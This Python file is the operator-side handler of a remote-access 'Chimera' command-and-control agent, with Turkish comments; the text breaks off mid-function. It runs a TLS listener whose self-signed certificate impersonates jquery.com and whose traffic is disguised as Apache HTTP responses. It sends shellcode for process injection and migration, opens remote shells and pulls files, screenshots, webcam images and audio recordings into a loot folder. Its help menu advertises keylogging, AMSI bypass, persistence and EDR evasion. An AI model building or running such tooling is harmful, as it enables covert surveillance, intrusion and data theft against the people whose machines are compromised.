"""
Chimera Multi-Handler Class
Mevcut exploit/multi/handler mimarisine uygun özel handler sınıfı.
Gelecekteki C2 (AES-256-GCM / ECDH) protokolüne hazırlık içerir.
"""

import ast
import base64
import contextlib
import os
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
from datetime import datetime
from pathlib import Path
from typing import Any

from rich import print

from core.cont import CERTS_DIR
from core.handler import BaseHandler
from core.shared_state import shared_state

# Sertifika dosyaları config/certs/ altında tutulur (kök dizin kirletilmez).
CERT_FILE = os.path.join(CERTS_DIR, "server.crt")
KEY_FILE = os.path.join(CERTS_DIR, "server.key")

# openssl subj değeri (kendi kendine imzalı sertifika)
CERT_SUBJECT = "/C=US/ST=California/L=San Francisco/O=jQuery Inc/CN=jquery.com"


def _project_root() -> Path:
    """Handler dosyasından proje kök dizinini çözer."""
    for parent in Path(__file__).resolve().parents:
        if (parent / "core").is_dir() and (parent / "modules").is_dir():
            return parent
    return Path.cwd()


def _default_module_dir() -> Path:
    """Operatör tarafındaki standart Chimera modül dizini."""
    return _project_root() / "modules" / "post" / "chimera"


def _module_summary(source: str) -> str:
    """Modül kaynağının ilk docstring satırını döndürür."""
    try:
        doc = ast.get_docstring(ast.parse(source)) or ""
    except SyntaxError:
        return ""
    return doc.strip().splitlines()[0] if doc.strip() else ""


def discover_local_modules(
    base_dir: Path | str | None = None,
) -> list[dict[str, str]]:
    """
    Yerel olarak yüklenebilecek Chimera modüllerini listeler.

    Args:
        base_dir (Path | str | None): Taranacak dizin. Verilmezse
            `modules/post/chimera/` kullanılır.

    Returns:
        list[dict[str, str]]: `name`, `path`, `summary` alanlarını içeren kayıtlar.
    """
    base = Path(base_dir) if base_dir else _default_module_dir()
    if not base.is_dir():
        return []

    modules: list[dict[str, str]] = []
    for path in sorted(base.glob("*.py")):
        if path.name.startswith("_"):
            continue
        try:
            source = path.read_text(encoding="utf-8", errors="ignore")
        except OSError:
            continue
        modules.append(
            {
                "name": path.stem,
                "path": str(path),
                "summary": _module_summary(source),
            }
        )
    return modules


def format_local_modules(
    modules: list[dict[str, str]], base_dir: Path | str | None = None
) -> str:
    """Yüklenebilir modül listesini kullanıcıya gösterilecek metne çevirir."""
    base = Path(base_dir) if base_dir else _default_module_dir()
    if not modules:
        return (
            f"[!] Yüklenebilir modül bulunamadı: {base}\n"
            "    loadmodule <dosya.py> ile istediğiniz yolu verebilirsiniz."
        )

    width = max(len(item["name"]) for item in modules)
    lines = [f"[*] Yüklenebilir yerel modüller ({base}):"]
    for item in modules:
        summary = f" — {item['summary']}" if item["summary"] else ""
        lines.append(f"  {item['name']:<{width}}  {item['path']}{summary}")
    lines.append("")
    lines.append("Yükle   : loadmodule <yol>")
    lines.append("Çalıştır: runmodule <ad> [fonksiyon]")
    lines.append("Yüklüleri gör: listmodules")
    return "\n".join(lines)


class Handler(BaseHandler):
    """
    Chimera Agent için özel handler sınıfı.
    """

    def __init__(self, options: dict[str, Any]):
        super().__init__(options)
        self.session_id = None
        self.cert_file = os.path.abspath(options.get("CERT_FILE", CERT_FILE))
        self.key_file = os.path.abspath(options.get("KEY_FILE", KEY_FILE))
        self.cert_ready = self.check_and_generate_cert()

    def check_and_generate_cert(self) -> bool:
        """
        SSL sertifikası yoksa üretir, üretilemezse False döner.

        Sertifika `config/certs/` altında tutulur; özel anahtar 0600 izinle
        yazılır. openssl argüman listesi ile çağrılır (shell=True kullanılmaz).

        Returns:
            bool: Sertifika mevcut ve kullanılabilir ise True.
        """
        if os.path.exists(self.cert_file) and os.path.exists(self.key_file):
            return True

        print(f"[*] SSL Sertifikası oluşturuluyor... ({self.cert_file})")
        try:
            os.makedirs(os.path.dirname(self.cert_file), exist_ok=True)
            os.makedirs(os.path.dirname(self.key_file), exist_ok=True)

            subprocess.check_call(
                [
                    "openssl",
                    "req",
                    "-new",
                    "-newkey",
                    "rsa:2048",
                    "-days",
                    "365",
                    "-nodes",
                    "-x509",
                    "-keyout",
                    self.key_file,
                    "-out",
                    self.cert_file,
                    "-subj",
                    CERT_SUBJECT,
                ],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )

            # Özel anahtar yalnızca sahibi tarafından okunabilsin
            with contextlib.suppress(OSError):
                os.chmod(self.key_file, 0o600)

            print("[+] Sertifika oluşturuldu.")
            return True

        except FileNotFoundError:
            print("[!] 'openssl' bulunamadı — SSL dinleyici başlatılamaz.")
            print("[*] macOS: brew install openssl | Linux: apt install openssl")
            return False
        except Exception as e:
            print(f"[!] Sertifika oluşturma hatası: {e}")
            print("[!] Lütfen openssl'in yüklü olduğundan emin olun.")
            return False

    def start(self):
        """
        Soketi oluşturur, bağlar ve dinlemeye başlar.
        Bağlantılar ayrı thread'de işlenir; accept kısa timeout ile
        stop()/CTRL+C'ye yanıt verir.
        """
        # Sertifika yoksa dinleyici hiç açılmaz (belirsiz SSL hatası yerine net mesaj)
        if not getattr(self, "cert_ready", False):
            print("[!] SSL sertifikası hazır değil — Chimera handler başlatılamıyor.")
            return False

        try:
            self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.sock.bind((self.lhost, self.lport))
            self.sock.listen(5)

            self.running = True
            poll_timeout = self.accept_timeout if self.accept_timeout > 0 else 0.5
            self.sock.settimeout(poll_timeout)
            print(f"[*] Dinleniyor: {self.lhost}:{self.lport}")
            print("[*] Durdurmak: jobs -k   |  ön planda beklemede: CTRL+C")

            while self.running:
                try:
                    client_sock, client_addr = self.sock.accept()
                    print(f"[+] Bağlantı geldi: {client_addr[0]}:{client_addr[1]}")

                    with self.clients_lock:
                        if len(self.clients) >= self.max_clients:
                            print(
                                f"[!] Maksimum istemci ({self.max_clients}); bağlantı reddedildi."
                            )
                            with contextlib.suppress(BaseException):
                                client_sock.close()
                            continue

                    self.client_sock = client_sock
                    self.client_addr = client_addr

                    session_id = None
                    if shared_state.session_manager:
                        connection_info = {
                            "host": client_addr[0],
                            "port": client_addr[1],
                            "type": "Chimera",
                        }
                        session_id = shared_state.session_manager.add_session(
                            self, connection_info
                        )
                        print(f"[*] Oturum açıldı: Session {session_id}")

                    client_thread = threading.Thread(
                        target=self._handle_client_thread,
                        args=(client_sock, client_addr, session_id),
                        daemon=True,
                    )
                    client_key = (
                        session_id if session_id is not None else id(client_sock)
                    )
                    with self.clients_lock:
                        self.clients[client_key] = {
                            "sock": client_sock,
                            "addr": client_addr,
                            "thread": client_thread,
                        }
                    client_thread.start()

                except TimeoutError:
                    continue
                except OSError:
                    if not self.running:
                        break
                    continue
                except KeyboardInterrupt:
                    raise
                except Exception as e:
                    if self.running:
                        print(f"[!] Bağlantı kabul hatası: {e}")

        except KeyboardInterrupt:
            print("\n[*] Dinleyici durduruluyor...")
        except Exception as e:
            print(f"[!] Hata: {e}")
        finally:
            self.stop()

    def handle_connection(
        self, client_sock: socket.socket, session_id: int | None = None
    ):
        """
        Yeni gelen bağlantıyı karşılar ve yönetir.
        """
        self.client_sock = client_sock
        self.session_id = session_id

        print(
            f"[*] Chimera Handler: Yeni bağlantı kabul edildi. (Session: {session_id})"
        )

        # 1. SSL/TLS Handshake (C2 Encryption)
        try:
            context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
            context.load_cert_chain(certfile=self.cert_file, keyfile=self.key_file)

            # AES-256-GCM / ECDH kullanımını teşvik et
            # Modern SSL varsayılanları genellikle bunu yapar ama biz yine de belirtelim
            try:
                context.set_ciphers(
                    "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384"
                )
            except Exception:
                pass  # Sistem desteklemiyorsa varsayılanları kullan

            self.client_sock = context.wrap_socket(client_sock, server_side=True)
            cipher = self.client_sock.cipher()
            print(
                f"[*] Şifreli Bağlantı Kuruldu: {cipher[0]} ({cipher[1]} bit) - {cipher[2]}"
            )

        except Exception as e:
            print(f"[!] SSL Handshake Hatası: {e}")
            return

        # 2. Ajan Kimlik Doğrulaması / Sistem Bilgisi Alma

        # 2. Ajan Kimlik Doğrulaması / Sistem Bilgisi Alma
        try:
            # İlk mesajın sysinfo olmasını bekliyoruz
            sysinfo = self.recv_data()
            if sysinfo:
                print(f"[+] Ajan Bilgisi: {sysinfo}")

                # Session manager'daki bilgiyi güncelle (Opsiyonel)
                if shared_state.session_manager and self.session_id:
                    session = shared_state.session_manager.get_session(self.session_id)
                    if session:
                        # Extra info olarak ekle
                        session["info"]["extra"] = sysinfo
                        # Session tipini güncelle
                        session["type"] = "Chimera"

        except Exception as e:
            print(f"[!] Handshake hatası: {e}")
            return

        # 3. Arka plan / Ön plan etkileşimi
        # MultiHandler her zaman thread açar ve (gerekirse) main thread'den 'interact' çağrısı yapar.
        # Biz burada sadece soket bağlantısını tutmakla yükümlüyüz.
        background = str(self.options.get("BACKGROUND", "false")).lower() in [
            "true",
            "1",
            "yes",
            "y",
        ]

        if background:
            if self.session_id and shared_state.session_manager:
                session = shared_state.session_manager.get_session(self.session_id)
                # Session içindeki sysinfo'dan PID'yi parse etmeye çalışabiliriz, veya ekrana sadece Thread/Session ID basabiliriz
                print(
                    f"[*] Chimera Session {self.session_id} arka planda açıldı. (PID: {threading.get_ident()})"
                )
            else:
                print(
                    f"[*] Chimera Session {self.session_id} arka planda açıldı. (PID: {threading.get_ident()})"
                )
            print(f"[*] Etkileşim için 'sessions -i {self.session_id}' kullanın.\n")

        # Peer ölünce dön — aksi halde ölü session listede kalır
        self.keep_connection_alive(self.client_sock)

    def interact(self, session_id: int):
        """
        Oturumla etkileşime geçen (Interactive Shell) metod.
        'sessions -i ID' komutuyla çağrılır.
        """
        self.interactive_session()

    def _loot_save_path(self, filename: str, category: str = "downloads") -> str:
        """Aktif workspace loot'una kaydet; yoksa CWD (geriye uyumlu)."""
        try:
            from core.workspace_manager import get_workspace_manager

            wm = get_workspace_manager()
            if wm and wm.active_name:
                return str(wm.resolve_save_path(filename, category=category))
        except Exception:
            pass
        if category in ("screenshots", "media", "logs"):
            d = os.path.join(os.getcwd(), category)
            os.makedirs(d, exist_ok=True)
            return os.path.join(d, filename)
        return os.path.join(os.getcwd(), filename)

    def send_data(self, data: str):
        """HTTP Response olarak şifreli veri gönderir."""
        if not self.client_sock:
            return
        try:
            encoded_body = data.encode("utf-8")

            # HTTP Response Oluştur (Obfuscation)
            http_response = (
                b"HTTP/1.1 200 OK\r\n"
                b"Server: Apache/2.4.41 (Ubuntu)\r\n"
                b"Date: "
                + time.strftime("%a, %d %b %Y %H:%M:%S GMT", time.gmtime()).encode()
                + b"\r\n"
                b"Content-Type: application/javascript; charset=utf-8\r\n"
                b"Content-Length: " + str(len(encoded_body)).encode() + b"\r\n"
                b"Connection: keep-alive\r\n"
                b"\r\n"
            )

            self.client_sock.sendall(http_response + encoded_body)
        except Exception as e:
            print(f"[!] Veri gönderme hatası: {e}")

    def recv_data(self) -> str:
        """HTTP Request içinden veriyi okur."""
        if not self.client_sock:
            return ""
        try:
            # Headerları oku (\r\n\r\n bulana kadar)
            header_buffer = b""
            while b"\r\n\r\n" not in header_buffer:
                chunk = self.client_sock.recv(1)
                if not chunk:
                    return ""
                header_buffer += chunk

            # Content-Length bul
            headers = header_buffer.decode("utf-8", errors="ignore")
            content_length = 0
            for line in headers.split("\r\n"):
                if line.lower().startswith("content-length:"):
                    with contextlib.suppress(BaseException):
                        content_length = int(line.split(":")[1].strip())

            # Body'yi oku
            body = b""
            while len(body) < content_length:
                chunk = self.client_sock.recv(content_length - len(body))
                if not chunk:
                    break
                body += chunk

            return body.decode("utf-8")
        except Exception as e:
            print(f"[!] Veri alma hatası: {e}")
            return ""

    def start_shell_mode(self, tunnel_port: int):
        """Ayrı TCP tüneli üzerinden shell etkileşimini yönetir.

        Agent tarafında açılan shell tüneline bağlanır, raw I/O yapar.
        Shell kapanınca sadece tünel soketi kapatılır; C2 bağlantısı korunur.

        Args:
            tunnel_port: Agent'ın açtığı shell tüneli port numarası.
        """
        print("-" * 50)
        print("[*] Raw Shell Moduna geçildi (Ayrı Tünel).")
        print("[*] Çıkış için 'exit' yazıp Enter'layın.")
        print("-" * 50)

        # ── 1. Agent'ın shell tüneline bağlan ──────────────────────
        # Agent'ın IP adresi = mevcut C2 bağlantısındaki peer
        try:
            agent_host = self.client_sock.getpeername()[0]
        except Exception:
            agent_host = self.lhost  # Fallback

        try:
            shell_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            shell_sock.settimeout(15)
            shell_sock.connect((agent_host, tunnel_port))
            shell_sock.settimeout(None)
            print(f"[*] Shell tüneline bağlanıldı: {agent_host}:{tunnel_port}")
        except Exception as e:
            print(f"[!] Shell tüneline bağlanılamadı: {e}")
            return

        # ── 2. Raw I/O: shell_sock ↔ kullanıcı terminal ───────────
        stop_event = threading.Event()

        def recv_loop():
            """Shell Socket -> STDOUT"""
            while not stop_event.is_set():
                try:
                    if not shell_sock:
                        break
                    data = shell_sock.recv(4096)
                    if not data:
                        stop_event.set()
                        break
                    print(data.decode("utf-8", errors="replace"), end="", flush=True)
                except Exception:
                    stop_event.set()
                    break

        t = threading.Thread(target=recv_loop, daemon=True)
        t.start()

        try:
            while not stop_event.is_set():
                try:
                    cmd = sys.stdin.readline()
                except EOFError:
                    break

                if not cmd:
                    break

                if cmd.strip() == "exit":
                    with contextlib.suppress(BaseException):
                        shell_sock.send(b"exit_shell_mode_now")
                    stop_event.set()
                    break

                try:
                    shell_sock.send(cmd.encode("utf-8"))
                except:
                    stop_event.set()
                    break

        except KeyboardInterrupt:
            with contextlib.suppress(BaseException):
                shell_sock.send(b"exit_shell_mode_now")
            stop_event.set()

        # ── 3. Temizlik — sadece shell soketini kapat ─────────────
        print("\n[*] Shell modundan çıkıldı.")
        with contextlib.suppress(BaseException):
            shell_sock.close()

        # C2 bağlantısı (self.client_sock) DOKUNULMAZ
        # Session silinmez — chimera prompt'a doğrudan dönülür

    def interactive_session(self):
        """Basit interaktif komut satırı."""
        print("-" * 50)
        print(
            f"[*] Chimera Session {self.session_id} aktif. Çıkmak için 'background' veya 'bg'."
        )
        print("[*] Modül listesi: 'modules' | Tüm komutlar: 'help'")
        print("-" * 50)

        while True:
            try:
                cmd = input(f"chimera ({self.session_id}) > ")
                if not cmd.strip():
                    continue

                # Kullanıcı yanlışlıkla kopyala-yapıştır yaparken "chimera (1) > " kısmını da alırsa temizle
                import re

                cmd = re.sub(r"^chimera\s*\(\d+\)\s*>\s*", "", cmd.strip())
                if not cmd:
                    continue

                cmd_lower = cmd.lower()

                if cmd_lower in ["exit", "quit"]:
                    # Session'ı kapat
                    print("[*] Bağlantı kapatılıyor...")
                    self.send_data("terminate")
                    if shared_state.session_manager and self.session_id:
                        with shared_state.session_manager.lock:
                            if self.session_id in shared_state.session_manager.sessions:
                                del shared_state.session_manager.sessions[
                                    self.session_id
                                ]
                    self.session_id = None
                    break

                if cmd_lower in ["background", "bg"]:
                    # Arka plana at (Session açık kalır)
                    print(f"[*] Session {self.session_id} arka plana atıldı.")
                    break

                # Yardım komutu
                if cmd_lower in ["help", "?"]:
                    help_text = """
╔════════════════════════════════════════════════════════════════╗
║              CHIMERA AGENT - KULLANILABILIR KOMUTLAR           ║
╚════════════════════════════════════════════════════════════════╝

[Oturum Yönetimi]
  background, bg        - Oturumu arka plana at
  exit, quit            - Ajanı sonlandır ve bağlantıyı kes

[Sistem Bilgisi]
  sysinfo               - Detaylı sistem bilgisi (OS, IP, process, yetki)
  detect                - Ortam analizi (AV/EDR ve VM/Sandbox tespiti)
  pwd                   - Mevcut dizini göster

[Dosya İşlemleri]
  ls [path]             - Dizin içeriğini listele
  cd <path>             - Dizin değiştir
  mkdir <path>          - Klasör oluştur
  rm <path>             - Dosya/klasör sil
  upload <local> [remote] - Dosya yükle
  download <remote>     - Dosya indir

[Gözetleme]
  screenshot [q] [fmt]  - Ekran görüntüsü al (Örn: screenshot 80 jpeg)
  webcam_snap           - Web kamerasından anlık görüntü al
  audio_record [sn]     - Mikrofondan ses kaydı al (Örn: audio_record 10)
  keylogger_start       - Keylogger başlat (Windows)
  keylogger_stop        - Keylogger durdur
  keylogger_dump        - Tuş kayıtlarını getir ve kaydet
  clipboard_get         - Pano içeriğini oku
  clipboard_set <text>  - Pano içeriğini değiştir

[Komut Çalıştırma]
  shell                 - İnteraktif shell başlat
  <komut>               - Sistem komutu çalıştır (örn: whoami, ipconfig)

[Modül Yönetimi]
  modules               - Yüklenebilir yerel modülleri listele
  loadmodule <file>     - Python modülünü hafızaya yükle (boş bırakılırsa liste)
  runmodule <name> [func] - Yüklü modülü çalıştır (func yoksa 'run')
  listmodules           - Hedefte yüklü modülleri ve fonksiyonlarını listele

[Evasion & Persistence]
  amsi_bypass           - Windows AMSI korumasını bellekte patchle (Bypass)
  persistence_install   - Ajanı sistem başlangıcına ekle (Kalıcılık)
  persistence_remove    - Kalıcılık ayarlarını temizle

[Process Injection / Migration]
  inject_list                         - Enjeksiyona uygun process'leri listele
  inject_shellcode <PID> <file>       - Shellcode dosyasını hedef PID'e enjekte et
  inject_shellcode_nt <PID> <file>    - NtCreateThreadEx ile enjeksiyon (EDR atlatma)
  inject_migrate <PID> [file]         - Hedef process'e migrate et (opsiyonel shellcode)

[Port Forwarding (Tünelleme)]
  portfwd add <port> <host> <port>    - Yeni port forwarding tüneli başlat
  portfwd list                        - Aktif tünelleri listele
  portfwd del <id>                    - Tüneli kaldır
  portfwd stop                        - Tüm tünelleri durdur

[Network Scanner (Ağ Tarama)]
  netscan sweep <CIDR> [timeout]      - Ping sweep (host keşfi)
  netscan arp [CIDR]                  - ARP tablosu taraması (Layer 2)
  netscan ports <HOST> [aralık]       - TCP port taraması (ör: 1-1024, 22,80,443)

═══════════════════════════════════════════════════════════════════
"""
                    print(help_text)
                    continue

                # Yüklenebilir yerel modülleri listele
                if cmd_lower in ("modules", "loadmodule", "loadmodule list"):
                    print(format_local_modules(discover_local_modules()))
                    continue

                # Modül Yükleme: Yerel Python dosyasını uzak ajanın belleğine yükle
                if cmd_lower.startswith("loadmodule "):
                    try:
                        parts = cmd.split(" ", 1)
                        if len(parts) < 2:
                            print("[!] Kullanım: loadmodule <local_file_path>")
                            continue

                        file_path = parts[1].strip()
                        if os.path.isdir(file_path):
                            print(
                                format_local_modules(
                                    discover_local_modules(file_path), file_path
                                )
                            )
                            continue
                        if not os.path.exists(file_path):
                            print(f"[!] Dosya bulunamadı: {file_path}")
                            continue

                        # Dosyayı oku ve encode et
                        with open(file_path, "rb") as f:
                            file_content = f.read()
                            b64_content = base64.b64encode(file_content).decode("utf-8")

                        # Dosya adından modül adı türet (uzantısız)
                        filename = os.path.basename(file_path)
                        module_name = os.path.splitext(filename)[0]

                        # Yeni komutu hazırla
                        print(
                            f"[*] Modül gönderiliyor: {module_name} ({len(file_content)} bytes)"
                        )
                        cmd = f"loadmodule {module_name} {b64_content}"

                    except Exception as e:
                        print(f"[!] Modül hazırlama hatası: {e!s}")
                        continue

                # Process Injection: Shellcode dosyasını oku ve enjekte et
                # Kullanım: inject_shellcode <PID> <local_shellcode_file>
                if cmd_lower.startswith("inject_shellcode ") or cmd_lower.startswith(
                    "inject_shellcode_nt "
                ):
                    try:
                        use_nt = cmd_lower.startswith("inject_shellcode_nt ")
                        prefix = (
                            "inject_shellcode_nt " if use_nt else "inject_shellcode "
                        )
                        rest = cmd[len(prefix) :].strip().split(None, 1)

                        if len(rest) < 2:
                            print(
                                f"[!] Kullanım: {prefix.strip()} <PID> <local_shellcode_file>"
                            )
                            continue

                        target_pid = rest[0]
                        sc_file_path = rest[1].strip()

                        if not os.path.exists(sc_file_path):
                            print(f"[!] Shellcode dosyası bulunamadı: {sc_file_path}")
                            continue

                        with open(sc_file_path, "rb") as _f:
                            sc_bytes = _f.read()

                        b64_sc = base64.b64encode(sc_bytes).decode("utf-8")
                        print(
                            f"[*] Shellcode yükleniyor: {sc_file_path} ({len(sc_bytes)} bytes) → PID {target_pid}"
                        )

                        nt_prefix = "nt:" if use_nt else ""
                        cmd = f"inject_shellcode_b64 {target_pid} {nt_prefix}{b64_sc}"

                    except Exception as e:
                        print(f"[!] Inject hazırlık hatası: {e!s}")
                        continue

                # inject_migrate <PID> [local_shellcode_file]
                if cmd_lower.startswith("inject_migrate "):
                    try:
                        rest = cmd[len("inject_migrate ") :].strip().split(None, 1)

                        if not rest:
                            print(
                                "[!] Kullanım: inject_migrate <PID> [local_shellcode_file]"
                            )
                            continue

                        target_pid = rest[0]

                        if len(rest) == 2:
                            sc_file_path = rest[1].strip()
                            if not os.path.exists(sc_file_path):
                                print(
                                    f"[!] Shellcode dosyası bulunamadı: {sc_file_path}"
                                )
                                continue

                            with open(sc_file_path, "rb") as _f:
                                sc_bytes = _f.read()

                            b64_sc = base64.b64encode(sc_bytes).decode("utf-8")
                            print(
                                f"[*] Migration shellcode hazırlanıyor: {sc_file_path} ({len(sc_bytes)} bytes) → PID {target_pid}"
                            )
                            cmd = f"inject_migrate {target_pid} {b64_sc}"
                        else:
                            cmd = f"inject_migrate {target_pid}"

                    except Exception as e:
                        print(f"[!] inject_migrate hazırlık hatası: {e!s}")
                        continue

                # Dosya Yükleme: Yerel dosyayı uzak sisteme transfer et
                if cmd_lower.startswith("upload "):
                    try:
                        parts = cmd.split(" ", 2)
                        if len(parts) < 2:
                            print("[!] Kullanım: upload <local_path> [remote_path]")
                            continue

                        local_path = parts[1]
                        remote_path = (
                            parts[2] if len(parts) > 2 else os.path.basename(local_path)
                        )

                        if not os.path.exists(local_path):
                            print(f"[!] Dosya bulunamadı: {local_path}")
                            continue

                        file_size = os.path.getsize(local_path)
                        chunk_size = 512 * 1024  # 512 KB
                        print(
                            f"[*] Dosya yükleniyor: {local_path} -> {remote_path} ({file_size} bytes)"
                        )

                        with open(local_path, "rb") as f:
                            offset = 0
                            while offset < file_size or file_size == 0:
                                chunk_data = f.read(chunk_size)
                                if not chunk_data and file_size > 0:
                                    break

                                b64_content = base64.b64encode(chunk_data).decode(
                                    "utf-8"
                                )
                                upload_cmd = (
                                    f"upload_chunk {remote_path} {offset} {b64_content}"
                                )
                                self.send_data(upload_cmd)
                                response = self.recv_data()

                                if response and "[+]" in response:
                                    offset += len(chunk_data)
                                    if file_size > 0:
                                        print(
                                            f"\r[*] İlerleme: {offset}/{file_size} bytes ({(offset / file_size) * 100:.1f}%)",
                                            end="",
                                            flush=True,
                                        )
                                    if file_size == 0:
                                        break  # Empty file uploaded
                                else:
                                    print(
                                        f"\n[!] Yükleme hatası (offset {offset}): {response}"
                                    )
                                    break
                        if offset >= file_size:
                            print("\n[+] Dosya başarıyla yüklendi!")
                        continue

                    except Exception as e:
                        print(f"[!] Upload hazırlık hatası: {e!s}")
                        continue

                # Dosya İndirme (Chunked)
                if cmd_lower.startswith("download "):
                    try:
                        parts = cmd.split(" ", 2)
                        if len(parts) < 2:
                            print("[!] Kullanım: download <remote_path> [local_path]")
                            continue

                        remote_path = parts[1]
                        if len(parts) > 2:
                            local_path = parts[2]
                        else:
                            local_path = self._loot_save_path(
                                os.path.basename(remote_path), category="downloads"
                            )

                        self.send_data(f"file_size {remote_path}")
                        resp = self.recv_data()

                        if resp and resp.startswith("FILE_SIZE_OK:"):
                            file_size = int(resp.split(":")[1])
                            print(
                                f"[*] Dosya indiriliyor: {remote_path} -> {local_path} ({file_size} bytes)"
                            )

                            chunk_size = 512 * 1024  # 512KB
                            offset = 0

                            with open(local_path, "wb") as f:
                                while offset < file_size or file_size == 0:
                                    to_read = (
                                        min(chunk_size, file_size - offset)
                                        if file_size > 0
                                        else 0
                                    )
                                    self.send_data(
                                        f"download_chunk {remote_path} {offset} {to_read}"
                                    )
                                    chunk_resp = self.recv_data()

                                    if chunk_resp and chunk_resp.startswith(
                                        "DOWNLOAD_CHUNK_OK:"
                                    ):
                                        b64_data = chunk_resp.split(":", 1)[1]
                                        chunk_data = base64.b64decode(b64_data)
                                        f.write(chunk_data)
                                        offset += len(chunk_data)
                                        if file_size > 0:
                                            print(
                                                f"\r[*] İlerleme: {offset}/{file_size} bytes ({(offset / file_size) * 100:.1f}%)",
                                                end="",
                                                flush=True,
                                            )
                                        if file_size == 0:
                                            break
                                    else:
                                        print(
                                            f"\n[!] İndirme hatası (offset {offset}): {chunk_resp}"
                                        )
                                        break
                                if offset >= file_size:
                                    print("\n[+] Dosya başarıyla indirildi!")
                        elif resp and resp.startswith("FILE_SIZE_ERROR:"):
                            print(f"[!] Dosya boyutu alınamadı: {resp}")
                        else:
                            # Fallback if agent doesn't support file_size (Legacy download)
                            print(
                                "[*] Chunked transfer desteklenmiyor, eski yöntem deneniyor..."
                            )
                            self.send_data(cmd)
                            response = self.recv_data()
                            if response and response.startswith("DOWNLOAD_OK:"):
                                b64_data = response.split(":", 1)[1]
                                file_content = base64.b64decode(b64_data)
                                with open(local_path, "wb") as f:
                                    f.write(file_content)
                                print(
                                    f"[+] Dosya başarıyla indirildi: {local_path} ({len(file_content)} bytes)"
                                )
                            else:
                                print(f"[!] İndirme hatası: {response}")
                        continue
                    except Exception as e:
                        print(f"[!] Download hazırlık hatası: {e!s}")
                        continue

                # Port Forwarding işlemleri (Handler yakalar ve ajana gönderir)
                if cmd_lower.startswith("portfwd "):
                    if len(cmd_lower.split()) < 2:
                        print("[!] Kullanım: portfwd <add|list|del|stop>")
                        continue
                    # Ajan tarafında çalışması için sadece yönlendir
                    self.send_data(cmd)
                    response = self.recv_data()
                    print(response)
                    continue

                # Network Scanner işlemleri (Ajan tarafında çalışır)
                if cmd_lower.startswith("netscan "):
                    if len(cmd_lower.split()) < 2:
                        print("[!] Kullanım: netscan <sweep|arp|ports|quick>")
                        continue
                    print("[*] Ağ taraması başlatıldı, lütfen bekleyin...")
                    self.send_data(cmd)
                    response = self.recv_data()
                    print(response)
                    continue

                # Komutu gönder
                self.send_data(cmd)

                # Shell Modu: İnteraktif shell oturumu başlat
                if cmd_lower == "shell":
                    # Agent artık SHELL_TUNNEL:<port> yanıtı gönderiyor
                    response = self.recv_data()

                    if response and response.startswith("SHELL_TUNNEL:"):
                        try:
                            tunnel_port = int(response.split(":")[1])
                            print(
                                f"[+] Shell oturumu başlatıldı. (Tünel port: {tunnel_port})"
                            )
                            self.start_shell_mode(tunnel_port)
                            # Shell modundan dönünce C2 bağlantısı hâlâ ayakta
                            # Doğrudan chimera prompt'a dön
                        except (ValueError, IndexError) as e:
                            print(f"[!] Shell tünel portu parse hatası: {e}")
                    elif response:
                        print(response)  # Hata mesajı
                    else:
                        print("[!] Shell başlatma yanıtı alınamadı.")
                    continue

                # Normal komut cevabı bekle
                response = self.recv_data()
                if response:
                    # Dosya İndirme: İndirilen dosyayı yerel sisteme kaydet
                    if response.startswith("DOWNLOAD_OK:"):
                        try:
                            # Format: DOWNLOAD_OK:<base64>
                            b64_data = response.split(":", 1)[1]
                            file_content = base64.b64decode(b64_data)

                            # Dosya adını komuttan çıkarmaya çalış
                            # Orijinal komut: download <remote_path>
                            # Biz burada orijinal 'cmd' değişkenini kullanıyoruz ama 'cmd' overwrite edilmiş olabilir mi?
                            # Hayır, 'download' komutu upload bloğuna girmediği için 'cmd' orijinal halinde.

                            parts = cmd.split(" ")
                            if len(parts) >= 2:
                                filename = os.path.basename(parts[1])
                            else:
                                filename = f"downloaded_{int(time.time())}.bin"

                            save_path = self._loot_save_path(
                                filename, category="downloads"
                            )

                            with open(save_path, "wb") as f:
                                f.write(file_content)

                            print(
                                f"[+] Dosya başarıyla indirildi: {save_path} ({len(file_content)} bytes)"
                            )
                        except Exception as e:
                            print(f"[!] Download kaydetme hatası: {e!s}")

                    # Ekran Görüntüsü: Gelen screenshot verisini dosyaya kaydet
                    elif response.startswith("SCREENSHOT_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            img_data = base64.b64decode(b64_data)

                            # Dosya formatını belirle (BMP veya PNG)
                            if img_data[:2] == b"BM":
                                ext = "bmp"
                            else:
                                ext = "png"

                            # Timestamp ile dosya adı oluştur
                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = (
                                f"screenshot_{timestamp}_session{self.session_id}.{ext}"
                            )
                            save_path = self._loot_save_path(
                                filename, category="screenshots"
                            )

                            with open(save_path, "wb") as f:
                                f.write(img_data)

                            # Dosya boyutunu insan okunabilir formata çevir
                            size_kb = len(img_data) / 1024
                            if size_kb > 1024:
                                size_str = f"{size_kb / 1024:.2f} MB"
                            else:
                                size_str = f"{size_kb:.2f} KB"

                            print("[+] 📸 Ekran görüntüsü kaydedildi!")
                            print(f"    Dosya : {save_path}")
                            print(f"    Boyut : {size_str}")
                            print(f"    Format: {ext.upper()}")
                        except Exception as e:
                            print(f"[!] Screenshot kaydetme hatası: {e!s}")

                    # Webcam Görüntüsü
                    elif response.startswith("WEBCAM_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            img_data = base64.b64decode(b64_data)

                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = (
                                f"webcam_{timestamp}_session{self.session_id}.jpeg"
                            )
                            save_path = self._loot_save_path(filename, category="media")

                            with open(save_path, "wb") as f:
                                f.write(img_data)

                            print("[+] 📷 Webcam görüntüsü kaydedildi!")
                            print(f"    Dosya : {save_path}")
                        except Exception as e:
                            print(f"[!] Webcam kaydetme hatası: {e!s}")

                    # Ses Kaydı
                    elif response.startswith("AUDIO_OK:"):
                        try:
                            b64_data = response.split(":", 1)[1]
                            wav_data = base64.b64decode(b64_data)

                            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
                            filename = f"audio_{timestamp}_session{self.session_id}.wav"
                            save_path = self._loot_save_path(filename, category="media")

                            with open(save_path, "wb") as f:
                                f.write(wav_data)

